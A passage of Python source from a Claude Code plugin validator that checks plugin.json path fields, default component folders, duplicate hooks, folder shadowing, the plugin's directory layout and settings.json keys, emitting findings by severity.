            elif isinstance(value, list) and key == "monitors":
                # `monitors` is the one path_field whose array form is an inline
                # list of monitor *objects* (dicts), not path strings — see the
                # spec (plugins-reference.md:268-318) and `validate_monitors_entries`,
                # which owns the full inline-array schema. Applying the generic
                # "each element must be a string path" rule here false-MAJORs every
                # spec-valid inline monitor (audit HIGH: "monitors[i] must be a
                # string path, got dict"). The string (path-reference) form is
                # still checked by the `isinstance(value, str)` branches above,
                # which `validate_monitors_entries` does NOT duplicate (no ./-prefix
                # or traversal check there). So: skip the list-element walk for
                # monitors; everything else falls through to the generic walk.
                pass
            elif isinstance(value, list):
                for i, path in enumerate(value):
                    if not isinstance(path, str):
                        report.major(
                            f"Field '{key}[{i}]' must be a string path, got {type(path).__name__}",
                            ".claude-plugin/plugin.json",
                        )
                    elif not path.startswith("./") and not (dot_ok and path == "."):
                        report.major(
                            f"Field '{key}[{i}]' path must start with './': {path}",
                            ".claude-plugin/plugin.json",
                        )
                    elif path_has_traversal(path):
                        report.major(
                            f"Field '{key}[{i}]' contains path-traversal segment '..': {path} — "
                            "paths escaping the plugin root do not resolve post-install "
                            "(plugins-reference.md:568-571)",
                            ".claude-plugin/plugin.json",
                        )
            elif isinstance(value, dict):
                # Inline configuration object - valid for hooks, mcpServers, lspServers
                if key in ("hooks", "mcpServers", "lspServers"):
                    report.passed(
                        f"Field '{key}' uses inline configuration object",
                        ".claude-plugin/plugin.json",
                    )
                else:
                    report.major(
                        f"Field '{key}' must be a string path or array, not an object",
                        ".claude-plugin/plugin.json",
                    )

    # Existence check on the four fields CC 2.1.283's `claude plugin validate`
    # now hard-fails on when their manifest path is missing or points outside
    # the plugin directory (changelog v2.1.283). Parity with CC's own validator
    # is the documented sync rule, so a missing target is a MAJOR here too.
    # Scoped to exactly those four fields — commands/skills list entries are
    # validated separately (validate_manifest_skill_paths for skills) and the
    # ../-traversal branch above already covers out-of-plugin paths for every
    # field, so this adds only the missing-on-disk half for the CC-named set.
    # The `experimental.themes` / `experimental.monitors` / `experimental.evals`
    # forms are checked in the experimental block above; the top-level
    # `themes`/`monitors` spellings share the same handler as the other
    # path_fields, so they are handled here.
    _cc_283_existence_fields = ("outputStyles", "themes", "monitors", "lspServers")
    for key in _cc_283_existence_fields:
        if key not in manifest:
            continue
        value = manifest[key]
        targets: list[str] = []
        if isinstance(value, str):
            targets.append(value)
        elif isinstance(value, list):
            targets.extend(t for t in value if isinstance(t, str))
        for target in targets:
            if path_has_traversal(target):
                continue  # already MAJOR'd by the traversal branch above
            resolved = (plugin_root / target).resolve()
            try:
                resolved.relative_to(plugin_root.resolve())
            except ValueError:
                continue  # out-of-plugin is the traversal branch's finding
            if not resolved.exists():
                report.major(
                    f"Field '{key}' path does not exist: {target} — CC v2.1.283 "
                    "`claude plugin validate` rejects a manifest path whose "
                    "target directory is missing (plugins-reference.md:568-571)",
                    ".claude-plugin/plugin.json",
                )

    # v2.1.287 mods `types` key (plugins-manifest-reference.md:146) — path to a
    # `.d.ts` file. CC requires it only when the mod uses `$.state`/adds a
    # namespace, which CPV cannot know statically, so only the shape is checked:
    # string, `./`-prefix, traversal, extension, on-disk existence. The
    # path_fields walk above does NOT cover `types` (not in path_fields). Same
    # MAJOR severity shape as the CC-2.1.283 existence fields.
    if "types" in manifest:
        _types_val = manifest["types"]
        if not isinstance(_types_val, str):
            report.major(
                f"Field 'types' must be a string path, got {type(_types_val).__name__}",
                ".claude-plugin/plugin.json",
            )
        elif not _types_val.startswith("./"):
            report.major(
                f"Field 'types' path must start with './': {_types_val}",
                ".claude-plugin/plugin.json",
            )
        elif path_has_traversal(_types_val):
            report.major(
                f"Field 'types' contains path-traversal segment '..': {_types_val} — "
                "paths escaping the plugin root do not resolve post-install "
                "(plugins-reference.md:568-571)",
                ".claude-plugin/plugin.json",
            )
        else:
            if not _types_val.endswith(".d.ts"):
                report.major(
                    f"Field 'types' must point to a .d.ts file (mod type "
                    f"declarations, plugins-manifest-reference.md:146): {_types_val}",
                    ".claude-plugin/plugin.json",
                )
            _types_resolved = (plugin_root / _types_val).resolve()
            try:
                _types_resolved.relative_to(plugin_root.resolve())
            except ValueError:
                pass  # out-of-plugin already MAJOR'd by traversal branch
            else:
                # is_file(), not exists(): a DIRECTORY named `types/index.d.ts/`
                # passed exists() but CC would fail to load it as a declaration
                # file (adversarial-review finding F5).
                if not _types_resolved.is_file():
                    report.major(
                        f"Field 'types' path does not exist: {_types_val} — a mod "
                        "declaring `types` must ship the .d.ts file "
                        "(plugins-manifest-reference.md:146)",
                        ".claude-plugin/plugin.json",
                    )
                else:
                    # C7 (TRDD-29QP66H2 batch 2), native 2.1.332 (p12, p15, p16, probes t-* of batch 2):
                    # every top-level `export` of the contract is followed by `type` or `interface`; the
                    # check reads tokens, not TypeScript (t-export-multiline passes). Only the contract the
                    # manifest names is held to it: a default ./types/index.d.ts is not (s3-default-contract-c7).
                    try:
                        _types_text = (
                            _types_resolved.read_bytes().decode("utf-8")
                            if _types_resolved.stat().st_size <= 2 * 1024 * 1024
                            else None
                        )
                    except UnicodeDecodeError:
                        _types_text = None
                    for _export_line, _export_word in (
                        scan_types_contract(_types_text).exports if _types_text is not None else ()
                    ):
                        report.major(
                            f"Field 'types' contract {_types_val}, line {_export_line}: `export` at the top level is "
                            "followed by `type` or `interface`: a contract exports types and nothing else "
                            f"(got `export {_export_word}`; TRDD-29QP66H2, oracle-derived from Claude Code 2.1.332)",
                            _types_val.removeprefix("./"),
                            _export_line,
                        )

    # Inline `userConfig` validation was removed here (v2.106): it duplicated
    # `validate_user_config_structure()` (called below at the end of this
    # function), so every userConfig defect was counted TWICE — inflating the
    # MAJOR/MINOR totals in the verdict's count table. The helper is now the
    # single source of truth: it owns the full v2.1.121 9-field schema AND the
    # non-dict / non-dict-entry MAJORs and the default/type-match check that
    # this inline block used to own (folded into the helper so no coverage was
    # lost).

    # Inline `channels` validation was removed here (v2.106), same reason: it
    # duplicated `validate_channels_structure()` (called below). The helper is
    # the single source of truth and is strictly broader — it resolves
    # mcpServers via `_mcp_server_keys` (handling the path-string and
    # {"mcpServers": {...}} wrapper forms the inline block never covered) and
    # validates per-channel userConfig.

    # Inline `lspServers` validation was removed here (TRDD-021250b5 Phase 3):
    # the comprehensive `validate_plugin_lsp()` is now the single source of truth
    # and is wired into parallel_tasks via the `validate_lsp` wrapper. It reads
    # plugin.json:lspServers itself (plus the external .lsp.json / lsp.json /
    # lsp-config.json / .vscode/settings.json files the inline block never
    # covered) and emits the correct severities, fixing the 8 severity
    # discrepancies the old inline block carried.

    # Claude Code auto-discovers standard directories at the plugin root.
    # Empirically verified 2026-04-18:
    #   - For commands/skills/outputStyles: pointing the manifest field at the default
    #     directory (e.g. "skills": "./skills/") is accepted and works fine — the docs
    #     even endorse this for "include the default in your array to keep both" form.
    #     CPV downgrades this to a MINOR redundancy nudge (was previously CRITICAL —
    #     false positive).
    #   - For hooks: pointing at the default directory (`hooks: "./hooks/"`, the DIR
    #     not the file) IS rejected by CC's validator with `hooks: Invalid input`. CPV
    #     keeps CRITICAL for this case.
    #   - For agents: see the dedicated `agents`-folder check below — folder paths in
    #     `agents` are ALWAYS rejected by CC with `agents: Invalid input`.
    # See `skills/cpv-fix-validation/references/empirical-loading-bugs.md` for evidence.
    auto_discovered_defaults = {
        "commands": "./commands/",
        "agents": "./agents/",
        "skills": "./skills/",
        "hooks": "./hooks/",
        "outputStyles": "./output-styles/",
    }
    # Fields where pointing at the default DIRECTORY actually breaks plugin loading
    # (verified empirically — CC's validator rejects these with `Invalid input`).
    breaks_loading_when_default = {"hooks"}
    for key, default_path in auto_discovered_defaults.items():
        if key not in manifest:
            continue
        value = manifest[key]
        # String pointing to the default directory
        if isinstance(value, str):
            normalized = value.replace("\\", "/").rstrip("/") + "/"
            if normalized == default_path:
                if key in breaks_loading_when_default:
                    report.critical(
                        f"Field '{key}' points to '{default_path}' which Claude Code rejects "
                        f"with `{key}: Invalid input` — the plugin will not load. Remove it "
                        "from plugin.json — only non-standard paths need explicit declaration.",
                        ".claude-plugin/plugin.json",
                    )
                elif key == "agents":
                    # Agents-folder rejection is handled by the dedicated agents check
                    # below (which provides a richer error message). Skip here.
                    pass
                else:
                    # commands / skills / outputStyles: redundant but harmless.
                    report.minor(
                        f"Field '{key}' points to '{default_path}' which Claude Code "
                        "auto-discovers anyway. This declaration is redundant. Remove the "
                        "field from plugin.json (the default folder is scanned automatically).",
                        ".claude-plugin/plugin.json",
                    )
        # Array of files inside the default directory
        elif isinstance(value, list) and all(isinstance(p, str) and p.startswith(default_path) for p in value):
            if key in breaks_loading_when_default:
                report.critical(
                    f"Field '{key}' lists items inside '{default_path}' which Claude Code "
                    f"rejects with `{key}: Invalid input` — the plugin will not load. "
                    "Remove it from plugin.json.",
                    ".claude-plugin/plugin.json",
                )
            elif key == "agents":
                # Skip — the dedicated agents check below handles this.
                pass
            else:
                report.minor(
                    f"Field '{key}' lists items inside '{default_path}' which Claude Code "
                    "auto-discovers anyway. This is redundant. Remove the field from "
                    "plugin.json (or include only items OUTSIDE the default folder).",
                    ".claude-plugin/plugin.json",
                )

    # `agents` field empirical constraint (NOT in docs schema): Claude Code's manifest
    # validator rejects ANY folder path in the `agents` field with the cryptic message
    # "agents: Invalid input" — both string and array forms, default folder OR not.
    # Only `.md` file paths are accepted. The docs' own complete-schema example
    # ("./custom/agents/") would actually fail this check. The default folder ./agents/
    # is no exception — empirically `agents: "./agents/"` ALSO fails with `Invalid input`
    # (auto_discovered_defaults CRITICAL skips agents because this dedicated check
    # provides the richer message).
    # If a plugin author skips `claude plugin validate` and publishes with a folder path,
    # CC silently drops the agents at runtime — no error in --debug log, agents simply
    # don't appear. Pre-empt CC's cryptic error with a clear, actionable message.
    # Empirical evidence: TRDD-20260418 (cpv-agents-other-folder-test, cpv-agents-default-test).
    agents_value = manifest.get("agents")
    if agents_value is not None:
        agents_paths: list[str] = []
        if isinstance(agents_value, str):
            agents_paths = [agents_value]
        elif isinstance(agents_value, list):
            agents_paths = [p for p in agents_value if isinstance(p, str)]
        for path_str in agents_paths:
            normalized = path_str.replace("\\", "/")
            # A folder path either ends with "/" or has no .md extension on its last segment.
            looks_like_folder = normalized.endswith("/") or not normalized.lower().endswith(".md")
            if not looks_like_folder:
                continue
            normalized_with_slash = normalized.rstrip("/") + "/"
            is_default = normalized_with_slash == "./agents/"
            extra_default_note = (
                (
                    " (Note: the default ./agents/ folder is auto-discovered — just remove "
                    "the 'agents' field entirely from plugin.json.)"
                )
                if is_default
                else ""
            )
            # Severity is MAJOR (not CRITICAL) by deliberate choice: an agents
            # folder-path drops ONLY the agents at runtime. The sibling
            # hooks-default check above is CRITICAL because its failure CASCADES
            # — a duplicate hooks file disables the plugin's OTHER capabilities
            # too (MCP servers fail with "hook-load-failed"), a strictly larger
            # blast radius. Both tiers block and mark the plugin INVALID, so the
            # verdict is correct either way; the tier difference reflects the
            # difference in blast radius, not a coverage gap.
            report.major(
                f"Field 'agents' contains folder path '{path_str}' — Claude Code's manifest validator "
                f"REJECTS folder paths in the 'agents' field with the cryptic error 'agents: Invalid input' "
                f"(both string and array forms). Only '.md' file paths are accepted. If you skip validate "
                f"and publish, CC silently drops the agents at runtime with no error. "
                f"Fix: list specific .md files like ['./agents/reviewer.md', './agents/tester.md'] "
                f"instead of '{path_str}'.{extra_default_note} Note: the docs' own complete-schema example "
                f"('./custom/agents/') is incorrect — it would also be rejected.",
                ".claude-plugin/plugin.json",
            )

    # Check for duplicate hooks loading — Claude Code auto-discovers hooks/hooks.json,
    # so explicitly pointing to it in plugin.json triggers a runtime ERROR with a CASCADE:
    # not only does Claude Code log "Duplicate hooks file detected" at runtime, but the
    # error also disables the plugin's other capabilities such as MCP servers
    # (debug log: "Plugin not available for MCP: <plugin>@inline - error type: hook-load-failed").
    # `claude plugin validate` does NOT catch this, so CPV emits MAJOR to give the author
    # a chance to spot the silent partial-failure mode before publishing.
    # Empirical evidence: TRDD-20260418 (cpv-hooks-doublefire-test) — hook fires once
    # (CC dedupes), but plugin's MCP servers fail to load with "hook-load-failed".
    # Handles BOTH string form ("./hooks/hooks.json") AND array form (["./hooks/hooks.json"])
    # AND path normalization (./hooks/./hooks.json, hooks\\hooks.json on Windows, etc.).
    def _is_default_hooks_path(path: str) -> bool:
        """True if path resolves to the auto-discovered hooks/hooks.json default."""
        normalized = path.replace("\\", "/")
        # Collapse "./" and "//" path segments — common authoring slip-ups.
        # We don't follow symlinks; static path equivalence is sufficient for this check.
        parts = [p for p in normalized.split("/") if p and p != "."]
        return parts == ["hooks", "hooks.json"]

    hooks_value = manifest.get("hooks")
    hooks_paths_to_check: list[str] = []
    if isinstance(hooks_value, str):
        hooks_paths_to_check = [hooks_value]
    elif isinstance(hooks_value, list):
        hooks_paths_to_check = [p for p in hooks_value if isinstance(p, str)]
    for hooks_path in hooks_paths_to_check:
        if _is_default_hooks_path(hooks_path):
            report.major(
                f"Field 'hooks' contains '{hooks_path}' which resolves to the auto-discovered "
                "'hooks/hooks.json' default. At runtime this triggers 'Duplicate hooks file detected' "
                "AND the cascading 'hook-load-failed' error DISABLES this plugin's MCP servers "
                "(silent partial failure — `claude plugin validate` does not catch it). "
                "Fix: remove the 'hooks' field from plugin.json (the default file is loaded automatically), "
                "or point it at a NON-default path like './hooks/extra.json'.",
                ".claude-plugin/plugin.json",
            )
            break  # Only emit once even if listed in array — the message is the same.

    # v2.84.0 — Plugin.json key shadows the default component folder (CC v2.1.140).
    # When plugin.json sets one of {commands, agents, skills, outputStyles},
    # the default folder is silently ignored at runtime: only the items the
    # author explicitly listed are loaded. Files left in the default folder
    # but not listed never reach Claude Code. CC's own /doctor / `claude plugin
    # list` / /plugin views started warning about this in v2.1.140; CPV emits
    # the same warning so authors catch the shadowing pre-publish.
    #
    # Coverage rules: the explicit value is considered to cover the default
    # folder if it (a) IS the default folder path as a string, (b) is an
    # array containing the default folder path, or (c) is an array that
    # lists every loadable item inside the default folder.
    _DEFAULT_COMPONENT_FOLDERS: tuple[tuple[str, str, tuple[str, ...]], ...] = (
        # (manifest_key, default_folder, file_extensions)
        ("commands", "commands", (".md",)),
        ("agents", "agents", (".md",)),
        ("outputStyles", "output-styles", (".md",)),
    )

    def _norm_path(p: str) -> str:
        """Canonicalize a plugin.json path to a relative POSIX path with no
        leading ``./`` and no trailing ``/``. Accepts both ``"./commands/"``
        and ``"commands"`` and normalizes them to ``"commands"``."""
        n = p.replace("\\", "/").strip().rstrip("/")
        while n.startswith("./"):
            n = n[2:]
        return n

    def _list_default_folder_files(folder: Path, exts: tuple[str, ...]) -> list[str]:
        """Return loadable items in ``folder`` as POSIX-style ``folder/name``
        strings (no leading ``./``), scanning only the top level."""
        if not folder.is_dir():
            return []
        items = sorted(
            p.name for p in folder.iterdir() if p.is_file() and p.suffix.lower() in exts and not p.name.startswith(".")
        )
        return [f"{folder.name}/{n}" for n in items]

    def _list_default_skill_dirs(folder: Path) -> list[str]:
        """Return skill subdirs in ``./skills/`` that contain SKILL.md.
        Each returned path is normalized (no leading ``./``, no trailing ``/``)."""
        if not folder.is_dir():
            return []
        items: list[str] = []
        for sub in sorted(folder.iterdir()):
            if not sub.is_dir() or sub.name.startswith("."):
                continue
            # Skill folder is loadable if it contains SKILL.md (case-insensitive on macOS).
            for entry in sub.iterdir():
                if entry.is_file() and entry.name.lower() == "skill.md":
                    items.append(f"{folder.name}/{sub.name}")
                    break
        return items

    def _emit_shadow_warning(
        key: str,
        default_rel: str,
        shadowed: list[str],
    ) -> None:
        # Cap the listing to keep the message terminal-friendly.
        shown = shadowed if len(shadowed) <= 6 else shadowed[:6] + [f"... and {len(shadowed) - 6} more"]
        report.major(
            f"Field '{key}' is set in plugin.json — Claude Code v2.1.140+ silently ignores "
            f"the default '{default_rel}' folder when the matching key is declared. "
            f"{len(shadowed)} item(s) inside the default folder will NOT load at runtime: "
            f"{shown}. Fix: either remove the '{key}' field from plugin.json so the default "
            f"folder is auto-discovered, or add the missing entries to the explicit '{key}' "
            f"list. CC's /doctor, `claude plugin list`, and /plugin now surface this warning.",
            ".claude-plugin/plugin.json",
        )

    def _shadowed_items(value: Any, folder_name: str, default_contents: list[str]) -> list[str]:
        """Return default-folder items not reached by ``value``. Empty list
        means the explicit value already covers everything (no warning)."""
        if isinstance(value, str):
            covered = {_norm_path(value)}
        elif isinstance(value, list):
            covered = {_norm_path(p) for p in value if isinstance(p, str)}
        else:
            covered = set()
        # A bare-folder reference (e.g. "commands" or "./commands/") covers
        # all current AND future content in that folder.
        if folder_name in covered:
            return []
        return [item for item in default_contents if _norm_path(item) not in covered]

    for key, folder_name, exts in _DEFAULT_COMPONENT_FOLDERS:
        if key not in manifest:
            continue
        default_folder = plugin_root / folder_name
        default_contents = _list_default_folder_files(default_folder, exts)
        if not default_contents:
            continue
        shadowed = _shadowed_items(manifest[key], folder_name, default_contents)
        if shadowed:
            _emit_shadow_warning(key, f"./{folder_name}/", shadowed)

    # Skills are folder-based (./skills/<name>/SKILL.md). Same shadowing rule:
    # a 'skills' key in plugin.json suppresses auto-discovery of ./skills/.
    if "skills" in manifest:
        skills_folder = plugin_root / "skills"
        default_skills = _list_default_skill_dirs(skills_folder)
        if default_skills:
            shadowed = _shadowed_items(manifest["skills"], "skills", default_skills)
            if shadowed:
                _emit_shadow_warning("skills", "./skills/", shadowed)

    # v2.22.0 spec-parity helpers — dependencies, userConfig sub-fields, channels/mcp
    # cross-ref, and monitors entry shape. Each helper is a no-op when the corresponding
    # field is absent so unused manifests pay zero extra cost.
    # v2.22.3 (TRDD-20108ab7): dependencies receives hosting_marketplace context
    # so cross-marketplace refs can be checked against the allowlist.
    # v2.79+ (TRDD-20108ab7, 2026-05-10): when caller did NOT supply explicit
    # hosting_marketplace, attempt on-disk auto-discovery so end-users running
    # ``validate_plugin <path>`` with NO marketplace flag also get the
    # cross-marketplace enforcement (Layout C / Layout B / cache layout).
    # Explicit context always wins over auto-discovery (test:
    # test_validate_manifest_explicit_context_overrides_auto_discovery).
    effective_hosting = hosting_marketplace
    if effective_hosting is None and "dependencies" in manifest:
        # Only pay the discovery cost when the manifest actually has deps.
        # Manifests with no dependencies field never trigger the cross-mkt
        # path, so the parent-walk filesystem cost would be wasted.
        effective_hosting = discover_hosting_marketplace(plugin_root)
    validate_dependencies(manifest, report, hosting_marketplace=effective_hosting)
    validate_user_config_structure(manifest, report)
    validate_channels_structure(manifest, plugin_root, report)
    validate_monitors_entries(manifest, plugin_root, report)
    # Hooks declared INLINE in plugin.json run through the same validate_hook
    # checks as the sidecar hooks/hooks.json (incl. the v2.1.207 shell rule).
    validate_inline_hooks(manifest, report, plugin_root)
    validate_undeclared_user_config_refs(manifest, plugin_root, report)

    return cast(dict[str, Any], manifest)


def validate_structure(plugin_root: Path, report: ValidationReport, marketplace_only: bool = False) -> None:
    """Validate plugin directory structure.

    Args:
        plugin_root: Path to the plugin directory
        report: ValidationReport to add results to
        marketplace_only: If True, .claude-plugin directory is optional
    """
    claude_plugin_dir = plugin_root / ".claude-plugin"
    if not claude_plugin_dir.is_dir():
        if marketplace_only:
            msg = ".claude-plugin absent (marketplace-only, uses marketplace.json)"
            report.passed(msg)
        else:
            report.critical(".claude-plugin directory not found")
            return
    else:
        report.passed(".claude-plugin directory exists")

    # Components must be at root, NOT in .claude-plugin
    for component in ["commands", "agents", "skills", "hooks", "scripts", "schemas", "bin"]:
        wrong_path = plugin_root / ".claude-plugin" / component
        if wrong_path.exists():
            report.critical(f"{component}/ must be at plugin root, not in .claude-plugin/")

    # Common directories
    common_dirs = {
        "commands": "INFO",
        "agents": "INFO",
        "skills": "INFO",
        "hooks": "INFO",
        "scripts": "INFO",
        "docs": "INFO",
        "output-styles": "INFO",
        "bin": "INFO",  # plugins.md L192 — contents added to Bash PATH while plugin enabled
        "monitors": "INFO",  # plugins-reference.md — background monitor definitions
    }

    for d, level in common_dirs.items():
        if (plugin_root / d).is_dir():
            report.passed(f"{d}/ directory exists")
        else:
            if level == "INFO":
                report.info(f"Optional directory {d}/ not found")
            else:
                report.minor(f"Directory {d}/ not found")

    # Check for non-standard directories — warn but don't block, since users
    # may add folders like libs/, modules/, resources/ needed by scripts.
    # Also dynamically discover folders referenced from manifest fields
    # (.mcp.json, .lsp.json, hooks, monitors, plugin.json mcpServers/lspServers
    # commands+args) so e.g. `mcp-server/` referenced via
    # `${CLAUDE_PLUGIN_ROOT}/mcp-server/index.js` doesn't false-positive.
    known_dirs = {
        ".claude-plugin",
        ".git",
        ".jj",  # Jujutsu VCS metadata (v2.1.86)
        ".sl",  # Sapling VCS metadata (v2.1.86)
        ".github",
        "commands",
        "agents",
        "skills",
        "hooks",
        "scripts",
        "docs",
        "rules",
        "schemas",
        "bin",  # plugins.md L192 — executables on PATH while plugin enabled
        "monitors",  # plugins-reference.md — background monitor definitions (v2.1.105+)
        "themes",  # plugins-reference.md "Directory | Purpose" table — color theme definitions.
        # A DEFAULT component dir (peer of skills/ agents/ commands/ output-styles/ bin/); it was
        # missing here, so a plugin shipping themes/ drew a publish-blocking RC-NONSTD-DIR-001 MAJOR.
        "servers",  # MCP server bundles per docs example: ${CLAUDE_PLUGIN_ROOT}/servers/db-server
        "templates",
        "tests",
        # Gap-report item A1 (mods): the mods spec documents types/index.d.ts (manifest `types`)
        # as part of a mod; native `claude plugin validate` 2.1.332 accepts it. A CPV-owned
        # known dir, NOT a manifest-driven exemption (owner policy, issue #237).
        "types",
        "test",  # singular variant
        # Common non-standard but legitimate dirs
        "lib",
        "libs",
        "modules",
        "resources",
        "assets",
        "data",
        "config",
        "configs",
        "examples",
        "samples",
        "references",
        # Developer tooling dirs
        "git-hooks",
        "fixtures",
        "vendor",
        "src",
        "dist",
        "build",
        "out",
        "target",
        "output-styles",
        "design",  # TRDD design docs (design/tasks/)
        "reports",  # v2.24.0 — report output folder; tracked finals live here, script output goes to reports_dev/ (see cpv_validation_common.resolve_reports_dir())
        "reviews",  # code-review output folder (recognised built-in; TRDD-02e1672b)
        "workflows",  # Workflow-DSL scripts (Claude Code 2.1.154+ Workflow tool / ultracode); #94. Files inside are still security-scanned — this only stops the structural RC-NONSTD-DIR-001 MAJOR.
        # Common dirs across many plugins (added v2.23.2 after empirical scan
        # of 160 installed plugins surfaced these as repeat false positives):
        "prompts",  # prompt templates (used by codex and most AI plugins)
        "demo",
        "demos",
        "eval",
        "evals",  # evaluation scripts (visualize, clean-viz)
        "node_modules",  # JavaScript dependencies — never publish, but common in dev caches
        "output",
        "outputs",
        "server",  # backend code (cc-plugin-viz, web-automation-suite)
        "public",  # public web assets (cc-plugin-viz)
        "static",  # static web assets
        "web",  # web frontend
        "shared",  # shared utilities
        "settings",  # plugin-managed settings (claude-code-settings)
        "guidances",  # AI guidance docs (claude-code-settings)
        "plugins",  # nested plugin defs (claude-code-settings)
        # Language source directories (plugins that ship native binaries often
        # bundle source for the platform-specific binaries in bin/):
        "rust",  # Rust source (perfect-skill-suggester, etc.)
        "go",  # Go source
        "python",  # Python source (less common when scripts/ exists, but seen)
        "node",  # Node.js source
        "ts",  # TypeScript source
        "js",  # JavaScript source
        "java",
        "kotlin",
        "swift",
        "ruby",
        "csharp",
        "cpp",
        "c",
    }
    referenced_dirs = _collect_manifest_referenced_dirs(plugin_root)

    # Submodule pattern: many plugins (especially Layout B nested ones) have a
    # subdirectory named after the plugin itself (e.g., `web-automation-suite/`
    # contains `web-automation-suite/`). Auto-allow this pattern. Read the plugin
    # name from .claude-plugin/plugin.json once.
    plugin_name_lower: str | None = None
    plugin_json_path = plugin_root / ".claude-plugin" / "plugin.json"
    if plugin_json_path.exists():
        try:
            pj = json.loads(plugin_json_path.read_text(encoding="utf-8"))
            if isinstance(pj, dict):
                pn = pj.get("name")
                if isinstance(pn, str):
                    plugin_name_lower = pn.lower()
        except (json.JSONDecodeError, OSError):
            pass

    # SECURITY (TRDD-02e1672b): CPV no longer honors a plugin-declared
    # `cpv.allow_root_dirs` allow-list — a plugin must not be able to exempt
    # its own directories from CPV's checks. Legitimate non-standard
    # directories are recognised by the built-in `known_dirs` set above (CPV's
    # own logic), by manifest references, by .gitignore, or by the
    # vendoring/submodule heuristics. The removed-key deprecation WARNING is
    # emitted once in validate_manifest (consolidated for all cpv.* opt-outs).
    # The .gitignore patterns are plugin-wide, so parse them once here (O(1)
    # instead of once per candidate directory). The gitignore helpers are
    # imported once rather than inside the loop body.
    gitignore_patterns: list[Any] | None = None
    try:
        from cpv_validation_common import (
            is_path_gitignored,  # noqa: PLC0415
            parse_gitignore,  # noqa: PLC0415
        )

        gitignore_path = plugin_root / ".gitignore"
        if gitignore_path.is_file():
            gitignore_patterns = parse_gitignore(gitignore_path)
    except (ImportError, OSError, ValueError):
        is_path_gitignored = None  # type: ignore[assignment]
        gitignore_patterns = None

    # Also skip hidden dirs and _dev dirs
    for item in plugin_root.iterdir():
        if not item.is_dir():
            continue
        dirname = item.name
        if dirname.startswith(".") or dirname.endswith("_dev"):
            continue
        dirname_lower = dirname.lower()
        if dirname_lower in known_dirs:
            continue
        if dirname_lower in referenced_dirs:
            # Folder is legitimately used by the plugin's manifest (MCP, LSP, hooks,
            # or monitor commands reference `${CLAUDE_PLUGIN_ROOT}/<dirname>/...`).
            # No warning needed — its purpose is self-documented by the manifest.
            continue
        if plugin_name_lower and dirname_lower == plugin_name_lower:
            # Submodule pattern: subdirectory named after the plugin itself.
            # Common in Layout B nested marketplaces and dev-cached plugins.
            continue
        # Issue #16 category H, task G round 3: a root dir named in CPV's own
        # VENDORED_DIR_NAMES, or one the git INDEX records as a submodule gitlink,
        # is not reported as non-standard. This exemption is for THIS check only;
        # its content is still scanned by every other rule (is_vendored_path is
        # tracked-only), and a .gitmodules entry without a gitlink exempts nothing.
        if _is_vendored_root_dir(dirname, plugin_root):
            continue
        # Issue #37 — directories the plugin excludes from distribution via
        # .gitignore are not part of "what the plugin ships" and therefore can't
        # cause an empty install (research material, fixtures, local builds).
        # Task G (4a, owner policy "everything that is git tracked must be
        # scanned"): .gitignore is plugin-controlled, so it only excuses a dir
        # that git PROVES holds no tracked file. A tracked file inside an ignored
        # dir ships anyway, and a non-git tree (an installed cache) cannot prove
        # anything, so both are still checked. Parsed ONCE above the loop.
        if gitignore_patterns is not None and is_path_gitignored is not None:
            try:
                ignored = is_path_gitignored(dirname, gitignore_patterns) or is_path_gitignored(
                    dirname + "/", gitignore_patterns
                )
            except (OSError, ValueError):
                ignored = False
            if ignored and is_untracked_in_git(dirname, plugin_root):
                continue
        # Severity: MAJOR (was WARNING). An earlier directive allowed a custom
        # folder declared in plugin.json; the owner policy (the scanned plugin
        # cannot customise CPV rules, issue #237) supersedes it. A non-standard
        # root folder is the #1 source of "the plugin published but installs to
        # nothing" because the install pipeline only knows about the standard
        # component directories.
        report.major(
            f"[RC-NONSTD-DIR-001] Non-standard directory '{dirname}/' — not part "
            "of the plugin spec and not recognised by CPV. Move its contents "
            "under a standard component dir (skills/agents/commands/hooks/"
            "scripts/...), gitignore it if it is dev-only and not shipped, or "
            "reference it from the manifest if a component genuinely uses it. "
            "Non-standard root dirs are the #1 cause of empty plugin installs "
            "because the install pipeline only loads from the standard "
            "directories."
        )

    # Validate plugin-shipped settings.json if present
    settings_path = plugin_root / "settings.json"
    if settings_path.exists():
        try:
            settings_data = json.loads(settings_path.read_text(encoding="utf-8"))
            if not isinstance(settings_data, dict):
                report.major("settings.json: root must be a JSON object", "settings.json")
            else:
                # "agent" is the primary plugin-level setting; "extraKnownMarketplaces"
                # is the v2.1.80 inline-marketplace declaration validated separately below.
                # "subagentStatusLine" is the v2.1.x plugin-scoped override (plugins.md:278-288).
                # TRDD-e2b17a61: "strictKnownMarketplaces" added so it does not emit a
                # spurious "unrecognized key" MINOR — its actual scope violation
                # (admin-managed only) is reported as a MAJOR below.
                recognized_keys = {
                    "agent",
                    "extraKnownMarketplaces",
                    "strictKnownMarketplaces",
                    "subagentStatusLine",
                }
                has_unrecognized = False
                for key in settings_data:
                    if key not in recognized_keys:
                        has_unrecognized = True
                        report.minor(
                            f"settings.json: unrecognized key '{key}' — supported plugin settings: {', '.join(sorted(recognized_keys))}",
                            "settings.json",
                        )
                # Validate 'agent' value references a real agent file
                if "agent" in settings_data:
                    agent_val = settings_data["agent"]
                    if isinstance(agent_val, str) and agent_val:
                        agents_dir = plugin_root / "agents"
                        agent_file = agents_dir / f"{agent_val}.md"
                        if agents_dir.is_dir() and not agent_file.is_file():
                            report.minor(
                                f"settings.json 'agent' value '{agent_val}' does not match any agent file in agents/",
                                "settings.json",
                            )
                    elif not isinstance(agent_val, str):
                        report.major(
                            f"settings.json 'agent' must be a string, got {type(agent_val).__name__}", "settings.json"
                        )
                # TRDD-e2b17a61 — v2.1.80+: validate extraKnownMarketplaces /
                # strictKnownMarketplaces by delegating to the dedicated
                # settings-marketplace validator. Wiring fires for EITHER block so
                # authors get schema validation for whichever they ship. Results
                # merge into this plugin report so all findings land in a single
                # report.
                #
                # Open question 3 (TRDD-e2b17a61): both keys are scope-mismatched
                # when they live in a plugin-shipped settings.json:
                #   - extraKnownMarketplaces: USER/PROJECT-scope (silently ignored
                #     from plugins) → emit WARNING so the author knows the
                #     declaration is a no-op for end users.
                #   - strictKnownMarketplaces: ADMIN-MANAGED-only allowlist → emit
                #     MAJOR because the author may be relying on lockdown that
                #     will never fire.
                has_extra_kn_mp = "extraKnownMarketplaces" in settings_data
                has_strict_kn_mp = "strictKnownMarketplaces" in settings_data
                if has_extra_kn_mp or has_strict_kn_mp:
                    from validate_settings_marketplace import (
                        validate_settings_marketplace_file,
                    )

                    sm_report = validate_settings_marketplace_file(settings_path)
                    report.merge(sm_report)

                    if has_extra_kn_mp:
                        report.warning(
